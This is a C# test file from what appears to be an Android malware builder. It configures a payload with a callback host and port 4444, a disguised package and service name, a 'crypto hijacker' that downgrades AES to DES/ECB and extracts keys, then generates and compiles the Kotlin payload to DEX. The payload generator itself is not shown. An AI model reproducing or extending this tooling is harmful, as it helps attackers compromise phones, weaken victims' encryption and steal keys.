using System;
using System.IO;
using System.Threading.Tasks;
using System.Diagnostics;
using System.Linq;
using System.Collections.Generic;

namespace TcpServerApp.Services.Elite
{
    /// <summary>
    /// سكريبت اختبار مخصص (Unit Test Script) للتحقق من سلامة عملية بناء محرك الكريبتو
    /// وتأكيد حقن خوارزميات التشفير بنجاح.
    /// </summary>
    public static class CryptoEngineTest
    {
        public static async Task<string> RunBuildTestAsync()
        {
            try
            {
                Debug.WriteLine("=== [START] CRYPTO ENGINE BUILD TEST ===");
                
                // 1. إعداد المتغيرات للاختبار
                var config = new AdvancedPayloadConfig
                {
                    Host = "192.168.1.100",
                    Port = 4444,
                    CustomPackageName = "com.research.crypto_test",
                    CustomServiceName = "DowngradeService",
                    
                    // تفعيل المحرك الجديد وإعداداته الديناميكية
                    EnableCryptoHijacker = true,
                    CryptoTargetProvider = "BouncyCastle", // اختبار مزود مختلف
                    CryptoDowngradeCipher = "DES/ECB/NoPadding",
                    CryptoTargetCipher = "AES/CBC/PKCS5Padding",
                    CryptoExtractKeys = true
                };

                // 2. توليد الكود واختبار نجاح الانغراس البرمجي
                Debug.WriteLine("[TEST] Generating Kotlin Payload...");
                string sourceCode = PayloadTemplates.GenerateAdvancedPayload(config);
                
                // التحقق من أن الكود يحتوي القيم الديناميكية الجديدة
                if (!sourceCode.Contains(config.CryptoTargetProvider) || 
                    !sourceCode.Contains(config.CryptoDowngradeCipher))
                {
                    return "❌ FAILED: The generated Kotlin code is missing dynamic Crypto properties!";
                }
                Debug.WriteLine("[TEST] Code injection successful.");

                // 3. اختبار عملية التشفير والتجميع (D8 Complier)
                Debug.WriteLine("[TEST] Invoking D8 Compiler Engine...");
                var generator = new KotlinPayloadGenerator();
                
                // استخدام دالة التجميع
                string dexPath = await generator.CompileFromSourceAsync(sourceCode);
                
                // 4. التحقق من المخرجات
                if (File.Exists(dexPath))
                {
                    Debug.WriteLine($"[TEST] ✅ SUCCESS! Crypto Engine DEX compiled at: {dexPath}");
                    return $"✅ SUCCESS!\nPayload compiled successfully.\nTarget Provider: {config.CryptoTargetProvider}\nDowngrade Route: {config.CryptoTargetCipher} -> {config.CryptoDowngradeCipher}\nOutput Path: {dexPath}";
                }
                else
                {
                    return "❌ FAILED: Compilation returned path but no file was found on disk!";
                }
            }
            catch (Exception ex)
            {
                Debug.WriteLine($"[TEST] ERROR: {ex.Message}");
                return $"❌ ERROR during build process:\n{ex.Message}";
            }
            finally
            {
                Debug.WriteLine("=== [END] CRYPTO ENGINE BUILD TEST ===");
            }
        }
    }
}
